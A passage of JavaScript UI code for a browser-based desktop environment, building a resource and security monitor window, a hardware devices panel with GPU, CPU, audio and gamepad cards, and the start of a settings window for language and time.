  // ---- 5. Rich Resource Monitor & Security Telemetry Dashboard -------------------------------------------------
  function openMonitorWindow() {
    const win = createOrFocusWindow({ id: 'monitor', appId: 'monitor', kind: 'native', title: 'Resource Monitor & Shield', icon: '◈', w: 820, h: 580, x: 160, y: 28 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="mon-wrap">' +
          '<div class="desk-kpis">' +
            '<div class="kpi-c k-fps"><dt>' + icUi('activity', 11) + ' FRAME RATE</dt><dd id="desk-kpi-fps">60 FPS</dd><small id="desk-kpi-fps-sub">0 dropped · 16.7 ms</small></div>' +
            '<div class="kpi-c k-cpu"><dt>' + icUi('zap', 11) + ' WASM COMPUTE</dt><dd id="desk-kpi-exec">0 us</dd><small id="desk-kpi-exec-sub">0.0% of 16.6 ms budget</small></div>' +
            '<div class="kpi-c k-app"><dt>' + icUi('grid', 11) + ' ACTIVE SANDBOXES</dt><dd id="desk-kpi-active">0 / 4</dd><small id="desk-kpi-sched">0 ctx switches</small></div>' +
            '<div class="kpi-c k-ipc"><dt>' + icUi('shield-ok', 11) + ' IPC SHIELD</dt><dd id="desk-kpi-ipc">0 ok</dd><small id="desk-kpi-ipc-sub">0 attacks blocked</small></div>' +
            '<div class="kpi-c k-mem"><dt>' + icUi('layers', 11) + ' KERNEL MEMORY</dt><dd id="desk-kpi-pmm">0 / 64</dd><small>IPC frames · 0 leaks</small></div>' +
            '<div class="kpi-c k-vlt"><dt>' + icUi('lock', 11) + ' VAULT SHA-256</dt><dd id="desk-kpi-vlt">Ready</dd><small id="desk-kpi-vlt-sub">0 files</small></div>' +
          '</div>' +
          '<div class="mon-charts">' +
            '<div class="mon-sec">' +
              '<div class="mon-sec-hd"><h3>Real-Time Performance Telemetry</h3><div class="mon-legend"><span class="lg-amb">● Frame ms</span><span class="lg-tea">● Wasm us</span><span class="dim">--- 60 Hz target</span></div></div>' +
              '<canvas id="mon-graph" width="520" height="132"></canvas>' +
            '</div>' +
            '<div class="mon-sec">' +
              '<div class="mon-sec-hd"><h3>Kernel Memory Map</h3><div class="mon-legend"><span class="lg-tea">■ Arena</span><span class="lg-amb">■ IPC</span><span class="dim">■ Free</span></div></div>' +
              '<div id="mon-pmm-grid" class="pmm-grid"></div>' +
              '<div id="mon-mem-summary" class="dim xs-note mon-mem-sub">64 zero-alloc kernel page frames</div>' +
            '</div>' +
          '</div>' +
          '<p id="desk-status" class="desk-banner-msg">All running apps are formally verified (JOT-WASM-CERT/1 · zero_alloc).</p>' +
          '<div id="desk-esc-alert" class="desk-esc-alert" hidden><span id="desk-esc-msg"></span><button id="desk-esc-go" type="button" class="primary xs">Auto-Optimize with AI</button></div>' +
          '<div class="mon-sec"><div class="mon-sec-hd"><h3>Running Sandboxed Processes (4 Isolated Wasm Slots)</h3><span class="dim xs-note">Click Focus / Pause / Tune / Stop</span></div><div id="mon-procs" class="mon-procs"></div></div>' +
          '<div class="mon-split">' +
            '<div class="mon-sec">' +
              '<h3>Capability IPC &amp; Isolation Audit</h3>' +
              '<div class="ipc-row"><b>ep0</b> <select id="desk-ipc-src-0"><option value="0">Slot 0</option><option value="1">Slot 1</option><option value="2">Slot 2</option><option value="3">Slot 3</option></select> → <select id="desk-ipc-dst-0"><option value="0">Slot 0</option><option value="1" selected>Slot 1</option><option value="2">Slot 2</option><option value="3">Slot 3</option></select> <button id="desk-ipc-toggle-0" type="button" class="xs">Grant</button></div>' +
              '<p id="desk-ipc-st-0" class="dim xs-note">Disconnected</p>' +
              '<div class="mcp-row"><button id="desk-ipc-forge" type="button" class="warn-btn xs">Test Forged IPC Attack</button></div>' +
            '</div>' +
            '<div class="mon-sec">' +
              '<h3>Signed Persistent Vault (SHA-256)</h3>' +
              '<div class="mcp-row">' +
                '<button id="desk-vault-save" type="button" class="primary xs">Seal &amp; Save</button>' +
                '<button id="desk-vault-restore" type="button" class="xs">Restore</button>' +
                '<button id="desk-vault-tamper" type="button" class="warn-btn xs">Test 1-Bit Tamper</button>' +
                '<button id="desk-vault-export" type="button" class="ghost xs">Export PC</button>' +
                '<button id="desk-vault-clear" type="button" class="ghost xs">Clear</button>' +
              '</div>' +
              '<p id="mon-vault-meta" class="dim xs-note">Ready</p>' +
            '</div>' +
          '</div>' +
          '<div class="mon-sec"><h3>Kernel Security Audit Log</h3><ol id="desk-log" class="log mon-log"></ol></div>' +
        '</div>';
      win.bodyEl.querySelector('#desk-ipc-toggle-0').onclick = () => {
        if (ipcRoutes[0].active) revokeIpcRoute(0);
        else grantIpcRoute(0, Number($('desk-ipc-src-0').value), Number($('desk-ipc-dst-0').value));
      };
      win.bodyEl.querySelector('#desk-ipc-forge').onclick = () => testForgedIpc(0);
      win.bodyEl.querySelector('#desk-vault-save').onclick = () => saveVault(false);
      win.bodyEl.querySelector('#desk-vault-restore').onclick = () => restoreVault(false);
      win.bodyEl.querySelector('#desk-vault-tamper').onclick = () => tamperVaultAudit();
      win.bodyEl.querySelector('#desk-vault-export').onclick = async () => {
        await saveVault(true);
        const rec = await storageGetVault();
        if (rec && sys()) { sys().downloadLocalFile('jot-os-workspace-' + rec.sha256.slice(0, 10) + '.json', JSON.stringify(rec, null, 2), 'application/json'); notify('Exported signed Workspace JSON to PC', 'ok'); }
      };
      win.bodyEl.querySelector('#desk-vault-clear').onclick = async () => {
        await storageClearVault();
        lastVaultInfo = { verified: false, sha256: '', savedAt: 0, apps: 0, elites: 0 };
        notify('Vault cleared', ''); renderMonitorWindow(true);
      };
      win.bodyEl.querySelector('#desk-esc-go').onclick = () => optimizeSlotWithAi(dk ? dk.num(DW.escSlot) : focusedSlot);

      // Pre-build 64 PMM cells once so we never recreate 64 DOM elements every 133ms
      const pmmEl = $('mon-pmm-grid');
      if (pmmEl) {
        pmmEl.replaceChildren(...Array.from({ length: 64 }, (_, i) => Object.assign(document.createElement('i'), { className: 'pmm-c', title: 'Frame #' + i })));
      }
      // Pre-build 4 stable process rows so clicking buttons inside Monitor NEVER misses!
      const procs = $('mon-procs');
      if (procs) {
        procs.replaceChildren(...slots.map(s => {
          const row = document.createElement('div');
          row.className = 'mon-proc-row';
          row.id = 'mon-proc-' + s.idx;
          row.innerHTML =
            '<div class="mon-proc-id"><span class="mon-slot-num">#' + s.idx + '</span><span class="mon-proc-ic"></span><b class="mon-proc-name">Empty</b><span class="mon-proc-st">IDLE</span></div>' +
            '<div class="proc-bar"><span class="proc-fill"></span></div>' +
            '<span class="mon-proc-us dim">idle</span>' +
            '<div class="mon-proc-acts">' +
              '<button type="button" class="ghost xs" data-act="focus" hidden>Focus</button>' +
              '<button type="button" class="ghost xs" data-act="pause" hidden>Pause</button>' +
              '<button type="button" class="xs" data-act="tune" hidden>Tune</button>' +
              '<button type="button" class="ghost xs" data-act="stop" hidden>×</button>' +
            '</div>';
          row.querySelector('[data-act="focus"]').onclick = () => { const w = windows.get('wasm-' + s.idx); if (w) { w.minimized = false; w.el.hidden = false; focusWindow(w.id); } };
          row.querySelector('[data-act="pause"]').onclick = () => togglePauseSlot(s.idx);
          row.querySelector('[data-act="tune"]').onclick = () => optimizeSlotWithAi(s.idx);
          row.querySelector('[data-act="stop"]').onclick = () => closeSlot(s.idx);
          return row;
        }));
      }
    }
    renderMonitorWindow(true);
    return win;
  }

  function drawResourceGraph() {
    const cv = $('mon-graph');
    if (!cv) return;
    const ctx = cv.getContext('2d');
    const w = cv.width, h = cv.height;
    ctx.fillStyle = '#06090f';
    ctx.fillRect(0, 0, w, h);
    ctx.strokeStyle = 'rgba(255,255,255,0.05)';
    ctx.lineWidth = 1;
    for (let y = 26; y < h; y += 26) { ctx.beginPath(); ctx.moveTo(0, y); ctx.lineTo(w, y); ctx.stroke(); }
    for (let x = 65; x < w; x += 65) { ctx.beginPath(); ctx.moveTo(x, 0); ctx.lineTo(x, h); ctx.stroke(); }

    // 16.67 ms (60 Hz) dashed target reference line
    const y16 = h - 10 - (16.67 / 33.33) * (h - 28);
    ctx.save();
    ctx.setLineDash([4, 4]);
    ctx.strokeStyle = 'rgba(240,168,72,0.34)';
    ctx.beginPath(); ctx.moveTo(0, y16); ctx.lineTo(w, y16); ctx.stroke();
    ctx.restore();

    if (resHistory.length >= 2) {
      const n = resHistory.length - 1;
      // Amber area + stroke: Frame pacing (ms)
      ctx.beginPath();
      resHistory.forEach((pt, i) => {
        const x = (i / n) * w;
        const y = h - 10 - (Math.max(0, Math.min(33.33, pt.frameMs || 16.67)) / 33.33) * (h - 28);
        if (i === 0) ctx.moveTo(x, y); else ctx.lineTo(x, y);
      });
      const gAmb = ctx.createLinearGradient(0, 16, 0, h);
      gAmb.addColorStop(0, 'rgba(240, 168, 72, 0.24)'); gAmb.addColorStop(1, 'rgba(240, 168, 72, 0.01)');
      ctx.strokeStyle = '#f0a848'; ctx.lineWidth = 1.8; ctx.stroke();
      ctx.lineTo(w, h); ctx.lineTo(0, h); ctx.closePath();
      ctx.fillStyle = gAmb; ctx.fill();

      // Teal area + stroke: Wasm Compute (us)
      const maxUs = Math.max(500, ...resHistory.map(r => r.totalUs));
      ctx.beginPath();
      resHistory.forEach((pt, i) => {
        const x = (i / n) * w;
        const y = h - 10 - (pt.totalUs / maxUs) * (h - 28);
        if (i === 0) ctx.moveTo(x, y); else ctx.lineTo(x, y);
      });
      const gTea = ctx.createLinearGradient(0, 16, 0, h);
      gTea.addColorStop(0, 'rgba(72, 212, 186, 0.32)'); gTea.addColorStop(1, 'rgba(72, 212, 186, 0.01)');
      ctx.strokeStyle = '#48d4ba'; ctx.lineWidth = 2.0; ctx.stroke();
      ctx.lineTo(w, h); ctx.lineTo(0, h); ctx.closePath();
      ctx.fillStyle = gTea; ctx.fill();
    }
    const last = resHistory[resHistory.length - 1];
    ctx.font = '600 10.5px ui-monospace, Consolas, monospace';
    ctx.fillStyle = '#f0a848';
    ctx.fillText('Frame ' + (last ? last.frameMs.toFixed(1) : '16.7') + ' ms', 8, 14);
    ctx.fillStyle = '#48d4ba';
    ctx.fillText('Wasm ' + (last ? last.totalUs : 0) + ' us', 118, 14);
    ctx.fillStyle = '#8fa3bd';
    ctx.fillText('Tick #' + (dk ? dk.num(DW.ticks) : 0), w - 96, 14);
  }

  function renderMonitorWindow(force = false) {
    if (!dk) return;
    if (force) renderStatusBarPills();
    const monWin = windows.get('monitor');
    if (!force && (!monWin || monWin.minimized)) return;

    const totalUs = dk.num(DW.totalExecUs);
    const budgetPct = Math.min(100, (totalUs / 16667) * 100);
    const activeCnt = dk.num(DW.activeSlots);
    const lastPt = resHistory[resHistory.length - 1];

    if ($('desk-kpi-fps')) $('desk-kpi-fps').textContent = deskFps + ' FPS';
    if ($('desk-kpi-fps-sub')) $('desk-kpi-fps-sub').textContent = deskDropped + ' dropped · ' + (lastPt ? lastPt.frameMs.toFixed(1) : '16.7') + ' ms';
    if ($('desk-kpi-exec')) $('desk-kpi-exec').textContent = totalUs + ' us';
    if ($('desk-kpi-exec-sub')) $('desk-kpi-exec-sub').textContent = budgetPct.toFixed(1) + '% of 16.6 ms budget';
    if ($('desk-kpi-active')) $('desk-kpi-active').textContent = activeCnt + ' / 4';
    if ($('desk-kpi-sched')) $('desk-kpi-sched').textContent = dk.num(DW.switches).toLocaleString('en') + ' switches';
    if ($('desk-kpi-ipc')) $('desk-kpi-ipc').textContent = dk.num(DW.ipcDelivered) + ' ok';
    if ($('desk-kpi-ipc-sub')) $('desk-kpi-ipc-sub').textContent = dk.num(DW.ipcRefused) + ' attacks blocked';
    if ($('desk-kpi-pmm')) $('desk-kpi-pmm').textContent = dk.num(DW.pmmInUse) + ' / 64';
    if ($('desk-kpi-vlt')) $('desk-kpi-vlt').textContent = lastVaultInfo.verified ? 'VERIFIED' : 'Unsaved';
    if ($('desk-kpi-vlt-sub')) $('desk-kpi-vlt-sub').textContent = Object.keys(vfs).length + ' workspace files';

    drawResourceGraph();
    const pmmEl = $('mon-pmm-grid');
    if (pmmEl && pmmEl.children.length === 64) {
      const bm = dk.pmmBitmap();
      let arenaCnt = 0, ipcCnt = 0;
      for (let i = 0; i < 64; i++) {
        const d = pmmEl.children[i];
        const ipcUsed = ((bm >> BigInt(i)) & 1n) === 1n;
        const slotIdx = Math.floor(i / 4);
        const arenaActive = i < 16 && slots[slotIdx] && slots[slotIdx].state > 0;
        if (ipcUsed) ipcCnt++; else if (arenaActive) arenaCnt++;
        const cls = 'pmm-c' + (ipcUsed ? ' used' : arenaActive ? ' slot-arena' : '');
        if (d.className !== cls) d.className = cls;
      }
      if ($('mon-mem-summary')) $('mon-mem-summary').textContent = arenaCnt + ' arena · ' + ipcCnt + ' IPC · ' + (64 - arenaCnt - ipcCnt) + ' free frames';
    }

    for (const s of slots) {
      const row = $('mon-proc-' + s.idx);
      if (!row) continue;
      const active = s.state > 0;
      const pct = s.state === 1 ? Math.min(100, Math.max(6, Math.round((s.execUs / 1600) * 100))) : 0;
      const icEl = row.querySelector('.mon-proc-ic');
      const icKey = active ? (s.appId || 'custom') : 'empty';
      if (icEl && icEl.dataset.k !== icKey) {
        icEl.dataset.k = icKey;
        icEl.innerHTML = active ? icApp(s.appId || 'custom', 18) : icUi('package', 15);
      }
      const nm = row.querySelector('.mon-proc-name');
      if (nm) nm.textContent = active ? s.label : 'Empty Slot';
      const st = row.querySelector('.mon-proc-st');
      if (st) {
        const modeTag = (s.gpuEnabled && s.gpuRenderer) ? s.gpuModeLabel : 'CPU';
        st.textContent = s.state === 1 ? ('RUN · ' + modeTag) : s.state === 2 ? 'PAUSED' : 'IDLE';
        st.className = 'mon-proc-st ' + (s.state === 1 ? 'st-run' : s.state === 2 ? 'st-pau' : 'st-idl');
      }
      const fill = row.querySelector('.proc-fill');
      if (fill) fill.style.width = pct + '%';
      const usEl = row.querySelector('.mon-proc-us');
      if (usEl) usEl.textContent = s.state === 1 ? (s.execUs + ' us') : s.state === 2 ? 'paused' : 'idle';
      row.querySelector('[data-act="focus"]').hidden = !active;
      const pb = row.querySelector('[data-act="pause"]');
      pb.hidden = !active;
      if (active) pb.textContent = s.state === 2 ? 'Resume' : 'Pause';
      row.querySelector('[data-act="tune"]').hidden = !(active && s.source);
      row.querySelector('[data-act="stop"]').hidden = !active;
    }

    const r0 = ipcRoutes[0];
    if ($('desk-ipc-st-0')) $('desk-ipc-st-0').textContent = r0.active ? 'GRANTED (Slot ' + r0.src + ' → Slot ' + r0.dst + ' · ' + dk.num(DW.ipcBase + 7) + ' msgs)' : 'Revoked';
    if ($('desk-ipc-toggle-0')) $('desk-ipc-toggle-0').textContent = r0.active ? 'Revoke' : 'Grant';
    if ($('mon-vault-meta')) {
      $('mon-vault-meta').textContent = lastVaultInfo.verified
        ? 'SHA-256 VERIFIED: ' + lastVaultInfo.sha256.slice(0, 20) + '… (' + Object.keys(vfs).length + ' files)'
        : 'Unsaved (' + Object.keys(vfs).length + ' files)';
    }
    const esc = dk.num(DW.escActive) === 1;
    if ($('desk-esc-alert')) {
      $('desk-esc-alert').hidden = !esc;
      if (esc) $('desk-esc-msg').textContent = 'Slot #' + dk.num(DW.escSlot) + ' (' + slots[dk.num(DW.escSlot)].label + ') needs tuning';
    }
    drainDeskLog();
  }

  function drainDeskLog() {
    if (!dk) return;
    const { total, lines } = dk.readLog();
    if (total === lastLogCount && $('desk-log') && $('desk-log').childElementCount > 0) return;
    lastLogCount = total;
    const ul = $('desk-log');
    if (!ul) return;
    ul.replaceChildren(...lines.map(line => {
      const li = document.createElement('li');
      li.textContent = line;
      if (/TAMPER|refused/.test(line)) li.className = 'reject-line';
      else if (/VERIFIED|sealed|cleared/.test(line)) li.className = 'heal-line';
      else if (/grant|delivered/.test(line)) li.className = 'evolve-line';
      return li;
    }));
    ul.scrollTop = ul.scrollHeight;
  }

  // ---- 6. Visual Devices & Interfaces Hardware Cockpit ---------------------------------------------------------
  function cleanGpuName(raw) {
    const s = String(raw || 'GPU');
    const m = s.match(/ANGLE\s*\([^,]+,\s*([^(]+?)(?:\s*\(0x[0-9a-f]+\))?(?:\s+Direct3D|\s+Vulkan|\s+OpenGL|\))/i);
    return m ? m[1].trim() : s.slice(0, 48);
  }

  async function refreshDevices() {
    if (!sys()) return null;
    lastHwProbe = await sys().probeInterfaces(deskFps);
    renderDevicesWindow();
    return lastHwProbe;
  }

  function openDevicesWindow() {
    const win = createOrFocusWindow({ id: 'devices', appId: 'devices', kind: 'native', title: 'Devices & Interfaces', icon: '⏣', w: 760, h: 520, x: 200, y: 44 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="hub-wrap">' +
          '<div class="hub-head"><div><b>Hardware &amp; System Interfaces</b><p class="dim xs-note">Live GPU, CPU, Studio Audio, Gamepad HID, Local Bridge &amp; Storage telemetry.</p></div><button type="button" class="primary xs ic-btn" id="dev-scan">' + icUi('refresh', 12) + '<span>Re-probe</span></button></div>' +
          '<div id="dev-summary" class="dev-summary"></div>' +
          '<div id="dev-grid" class="dev-grid"></div>' +
        '</div>';
      win.bodyEl.querySelector('#dev-scan').onclick = () => refreshDevices();
    }
    if (lastHwProbe) renderDevicesWindow();
    refreshDevices();
    return win;
  }

  function renderDevicesWindow() {
    const grid = $('dev-grid'), sum = $('dev-summary');
    if (!grid || !lastHwProbe) return;
    const h = lastHwProbe;
    const padLive = sys() ? sys().pollGamepads() : { connected: false, pads: [] };
    const sinkCount = (h.audio.outputs && h.audio.outputs.length) || 1;
    const gpuShort = cleanGpuName(h.display.gpu.renderer);
    const storPct = h.localLink.storage.quotaMB > 0 ? Math.min(100, (h.localLink.storage.usageMB / h.localLink.storage.quotaMB) * 100) : 0;

    if (sum) {
      const pills = [
        { ok: true, ic: 'zap', txt: gpuShort + ' (' + h.display.gpu.api + ')' },
        { ok: true, ic: 'cpu', txt: h.cpu.cores + ' Cores' + (h.cpu.memoryGB ? (' · ' + h.cpu.memoryGB + ' GB') : '') + (h.cpu.wasmSimd ? ' · SIMD128' : '') },
        { ok: !h.audio.muted, ic: h.audio.muted ? 'volume-mute' : 'volume-on', txt: h.audio.muted ? 'Audio Muted' : ('Audio ' + h.audio.volume + '% · 44.1 kHz') },
        { ok: h.localLink.bridgeConnected, ic: 'globe', txt: h.localLink.bridgeConnected ? ('Bridge ONLINE · ' + h.localLink.bridgePingMs + ' ms') : 'Static Web Mode' },
      ];
      sum.replaceChildren(...pills.map(p => {
        const el = document.createElement('div');
        el.className = 'dev-sum-pill' + (p.ok ? ' ok' : '');
        el.innerHTML = icUi(p.ic, 13) + '<span></span>';
        el.querySelector('span').textContent = p.txt;
        return el;
      }));
    }

    const cards = [
      {
        ic: 'zap', accent: 'teal', title: 'Graphics & Display',
        badge: h.display.gpu.api === 'WebGL 2.0' ? 'HDR 3D READY' : h.display.gpu.api, badgeOk: h.display.gpu.api === 'WebGL 2.0',
        main: gpuShort,
        specs: [
          ['Display', h.display.screen + ' · DPR ' + h.display.dpr + 'x'],
          ['Viewport', h.display.viewport + ' @ ' + h.display.fps + ' FPS'],
        ],
        note: h.display.gpu.renderer,
      },
      {
        ic: 'cpu', accent: 'amber', title: 'CPU & Wasm Compute',
        badge: h.cpu.wasmSimd ? 'SIMD128 ON' : 'SCALAR', badgeOk: h.cpu.wasmSimd,
        main: h.cpu.cores + ' Logical Cores' + (h.cpu.memoryGB ? (' · ' + h.cpu.memoryGB + ' GB RAM') : ''),
        specs: [
          ['Platform', h.cpu.platform],
          ['Isolation', '4 Zero-Alloc Wasm Arenas'],
        ],
        note: 'Verified pure-.jots kernels + deterministic 60 Hz scheduler',
      },
      {
        ic: h.audio.muted ? 'volume-mute' : 'volume-on', accent: 'violet', title: 'Studio Audio Engine',
        badge: h.audio.muted ? 'MUTED' : ('ACTIVE ' + h.audio.volume + '%'), badgeOk: !h.audio.muted,
        main: (h.audio.sampleRate / 1000).toFixed(1) + ' kHz Mastering Bus · ' + sinkCount + ' Output',
        bar: { pct: h.audio.muted ? 0 : h.audio.volume, label: 'Master Level' },
        specs: [
          ['DSP Chain', 'EQ + Haas Stereo + Hall Reverb + Limiter'],
          ['Output Switch', h.audio.sinkSupported ? 'Supported (in Volume menu)' : 'Browser default'],
        ],
      },
      {
        ic: 'gamepad', accent: 'blue', title: 'Gamepad & HID Input',
        badge: padLive.connected ? 'PAD CONNECTED' : 'STANDBY', badgeOk: padLive.connected,
        main: padLive.connected ? padLive.pads[0].id.slice(0, 38) : ('Keyboard · Pointer' + (h.input.touch ? ' · Touch' : '')),
        specs: padLive.connected
          ? [['Analog Stick', '(' + padLive.pads[0].ax + ', ' + padLive.pads[0].ay + ')'], ['Buttons', padLive.pads[0].pressed.join(', ') || 'idle']]
          : [['Controllers', 'Xbox / PlayStation / Switch / USB HID'], ['Tip', 'Connect pad & press any button to activate']],
      },
      {
        ic: 'globe', accent: 'teal', title: 'Local PC Bridge & AI',
        badge: h.localLink.bridgeConnected ? ('ONLINE · ' + h.localLink.bridgePingMs + ' ms') : 'STATIC MODE', badgeOk: h.localLink.bridgeConnected,
        main: h.localLink.bridgeConnected ? (h.localLink.bridgeModels.length + ' Local AI Engine(s) Linked') : 'Running Standalone in Browser',
        specs: [
          ['Origin', h.localLink.hostOrigin],
          ['Engines', h.localLink.bridgeModels.length ? h.localLink.bridgeModels.join(', ') : 'Use BYOK in AI Hub or run locally'],
        ],
      },
      {
        ic: 'lock', accent: 'amber', title: 'Storage & Vault Sync',
        badge: lastVaultInfo.verified ? 'SHA-256 SEALED' : 'READY', badgeOk: lastVaultInfo.verified,
        main: h.localLink.storage.usageMB + ' MB / ' + h.localLink.storage.quotaMB.toLocaleString('en') + ' MB',
        bar: { pct: Math.max(2, storPct), label: 'Browser Quota Used' },
        specs: [
          ['Local Sync', 'Drag-Drop · Clipboard: ' + (h.localLink.clipboardApi ? 'Ready' : 'No') + ' · FS API: ' + (h.localLink.fileSystemAccess ? 'Yes' : 'Fallback')],
          ['Workspace', Object.keys(vfs).length + ' files in /home Vault'],
        ],
      },
    ];

    grid.replaceChildren(...cards.map(c => {
      const el = document.createElement('div');
      el.className = 'dev-card dev-acc-' + c.accent;
      el.innerHTML =
        '<div class="dev-card-hd">' +
          '<div class="dev-card-ttl"><span class="dev-ic-box">' + icUi(c.ic, 15) + '</span><b></b></div>' +
          '<span class="dev-badge' + (c.badgeOk ? ' ok' : '') + '"></span>' +
        '</div>' +
        '<div class="dev-main"></div>' +
        '<div class="dev-bar-slot"></div>' +
        '<div class="dev-specs"></div>' +
        '<div class="dim xs-note dev-sub-note"></div>';
      el.querySelector('b').textContent = c.title;
      el.querySelector('.dev-badge').textContent = c.badge;
      el.querySelector('.dev-main').textContent = c.main;
      if (c.bar) {
        const bs = el.querySelector('.dev-bar-slot');
        bs.innerHTML = '<div class="dev-meter"><i class="dev-meter-fill"></i></div>';
        bs.querySelector('.dev-meter-fill').style.width = Math.max(0, Math.min(100, c.bar.pct)) + '%';
      }
      const sp = el.querySelector('.dev-specs');
      for (const [k, v] of (c.specs || [])) {
        const row = document.createElement('div');
        row.className = 'dev-spec-row';
        row.innerHTML = '<span class="dim"></span><b></b>';
        row.querySelector('span').textContent = k;
        row.querySelector('b').textContent = v;
        sp.appendChild(row);
      }
      const nt = el.querySelector('.dev-sub-note');
      if (c.note) nt.textContent = c.note; else nt.hidden = true;
      return el;
    }));
  }

  // ---- 6B. System Settings App (Language, Timezone & Clock, Appearance, Graphics & Audio, Security, About) ----
  function formatLiveClockParts(now = new Date()) {
    const loc = osSettings.lang === 'ja' ? 'ja-JP' : 'en-US';
    const tz = resolvedTimeZone();
    let timeStr = '', fullDate = '', shortDate = '', tzShort = tz;
    try {
      const tOpts = { timeZone: tz, hour: '2-digit', minute: '2-digit', hour12: !!osSettings.hour12 };
      if (osSettings.showSeconds) tOpts.second = '2-digit';
      timeStr = new Intl.DateTimeFormat(loc, tOpts).format(now);
      fullDate = new Intl.DateTimeFormat(loc, { timeZone: tz, year: 'numeric', month: 'long', day: 'numeric', weekday: 'short' }).format(now);
      shortDate = new Intl.DateTimeFormat(loc, { timeZone: tz, month: 'short', day: 'numeric' }).format(now);
      const parts = new Intl.DateTimeFormat('en-US', { timeZone: tz, timeZoneName: 'shortOffset' }).formatToParts(now);
      const off = (parts.find(p => p.type === 'timeZoneName') || {}).value || '';
      tzShort = off ? (tz + ' · ' + off) : tz;
    } catch {
      timeStr = String(now.getHours()).padStart(2, '0') + ':' + String(now.getMinutes()).padStart(2, '0');
      fullDate = now.toDateString();
      shortDate = (now.getMonth() + 1) + '/' + now.getDate();
    }
    const barStr = osSettings.showDate ? (shortDate + '  ' + timeStr) : timeStr;
    return { timeStr, fullDate, shortDate, tzShort, barStr };
  }

  function openSettingsWindow(initialTab = settingsActiveTab || 'datetime') {
    const validTabs = ['datetime', 'appearance', 'graphics', 'security', 'about'];
    if (validTabs.includes(initialTab)) settingsActiveTab = initialTab;
    const win = createOrFocusWindow({
      id: 'settings', appId: 'settings', kind: 'native',
      title: tr('settingsTitle'), icon: '⚙', w: 800, h: 560, x: 150, y: 30,
    });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="set-shell">' +
          '<nav class="set-nav" id="set-nav" aria-label="Settings categories"></nav>' +
          '<div class="set-panel" id="set-panel"></div>' +
        '</div>';
    }
    renderSettingsWindow();
    if (sys() && sys().listAudioOutputs) sys().listAudioOutputs().then(() => { if (windows.has('settings') && settingsActiveTab === 'graphics') renderSettingsWindow(); }).catch(() => {});
    return win;
  }

  function mkSettingRow(title, hint, ctrlEl) {
    const row = document.createElement('div');
    row.className = 'set-row';
    const info = document.createElement('div');
    info.className = 'set-row-info';
    const b = document.createElement('b'); b.textContent = title;
    const sp = document.createElement('span'); sp.textContent = hint;
    info.append(b, sp);
    row.append(info, ctrlEl);
    return row;
  }

  function mkSwitch(checked, onChange, ariaLabel) {
    const lbl = document.createElement('label');
    lbl.className = 'set-switch';
    const inp = document.createElement('input');
    inp.type = 'checkbox';
    inp.checked = !!checked;
    if (ariaLabel) inp.setAttribute('aria-label', ariaLabel);
    inp.onchange = () => onChange(inp.checked);
    const bar = document.createElement('i');
    lbl.append(inp, bar);
    return lbl;
  }

  function mkSeg(options, activeVal, onPick) {
    const wrap = document.createElement('div');
    wrap.className = 'set-seg';
    for (const o of options) {
      const b = document.createElement('button');
      b.type = 'button';
      b.textContent = o.label;
      if (o.value === activeVal) b.classList.add('on');
      b.onclick = () => onPick(o.value);
      wrap.appendChild(b);
    }
    return wrap;
  }

  function renderSettingsWindow() {
    const nav = $('set-nav'), panel = $('set-panel');
    if (!nav || !panel) return;
    const isJa = osSettings.lang === 'ja';
    const cats = [
      { id: 'datetime',   ic: 'clock',     label: tr('navDatetime') },
      { id: 'appearance', ic: 'palette',   label: tr('navAppearance') },
      { id: 'graphics',   ic: 'zap',       label: tr('navGraphics') },
      { id: 'security',   ic: 'shield-ok', label: tr('navSecurity') },
      { id: 'about',      ic: 'info',      label: tr('navAbout') },
    ];
    nav.innerHTML = '<div class="set-nav-title">' + tr('settingsTitle') + '</div>';
    for (const c of cats) {
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'set-nav-btn' + (settingsActiveTab === c.id ? ' on' : '');
      b.dataset.setTab = c.id;
      b.innerHTML = icUi(c.ic, 15) + '<span></span>';
      b.querySelector('span').textContent = c.label;
      b.onclick = () => { settingsActiveTab = c.id; renderSettingsWindow(); };
      nav.appendChild(b);
    }

    panel.replaceChildren();
    const mkHead = (title, sub) => {
      const hd = document.createElement('div');
      hd.className = 'set-head';
      const h3 = document.createElement('h3'); h3.textContent = title;
      const p = document.createElement('p'); p.textContent = sub;
      hd.append(h3, p);
      return hd;
    };

    if (settingsActiveTab === 'datetime') {
      panel.appendChild(mkHead(tr('secLangTime'), tr('secLangTimeSub')));
      const clk = formatLiveClockParts();
      const card = document.createElement('div');
      card.className = 'set-clock-card';
      card.innerHTML =
        '<div id="set-live-time" class="set-clock-time"></div>' +
        '<div class="set-clock-meta"><div id="set-live-date" class="set-clock-date"></div><div id="set-live-tz" class="set-clock-tz"></div></div>';
      card.querySelector('#set-live-time').textContent = clk.timeStr;
      card.querySelector('#set-live-date').textContent = clk.fullDate;
      card.querySelector('#set-live-tz').textContent = clk.tzShort;
      panel.appendChild(card);

      const grp = document.createElement('div');
      grp.className = 'set-group';
      grp.appendChild(mkSettingRow(
        tr('lblLang'), tr('lblLangHint'),
        mkSeg([{ value: 'ja', label: '日本語' }, { value: 'en', label: 'English' }], osSettings.lang, v => {
          osSettings.lang = v;
          applyOsSettings(true);
          notify(v === 'ja' ? '表示言語を日本語に変更しました' : 'Display language set to English', 'ok');
        })
      ));

      const tzSel = document.createElement('select');
      tzSel.id = 'set-tz-select';
      tzSel.className = 'set-select';
      for (const o of TZ_OPTIONS) {
        const opt = document.createElement('option');
        opt.value = o.v;
        opt.textContent = isJa ? o.labelJa : o.labelEn;
        tzSel.appendChild(opt);
      }
      tzSel.value = TZ_OPTIONS.some(o => o.v === osSettings.timezone) ? osSettings.timezone : 'auto';
      tzSel.onchange = () => { osSettings.timezone = tzSel.value; applyOsSettings(true); };
      grp.appendChild(mkSettingRow(tr('lblTz'), tr('lblTzHint'), tzSel));

      grp.appendChild(mkSettingRow(tr('lblHour12'), tr('lblHour12Hint'), mkSwitch(osSettings.hour12, v => { osSettings.hour12 = v; applyOsSettings(true); }, tr('lblHour12'))));
      grp.appendChild(mkSettingRow(tr('lblSeconds'), tr('lblSecondsHint'), mkSwitch(osSettings.showSeconds, v => { osSettings.showSeconds = v; applyOsSettings(true); }, tr('lblSeconds'))));
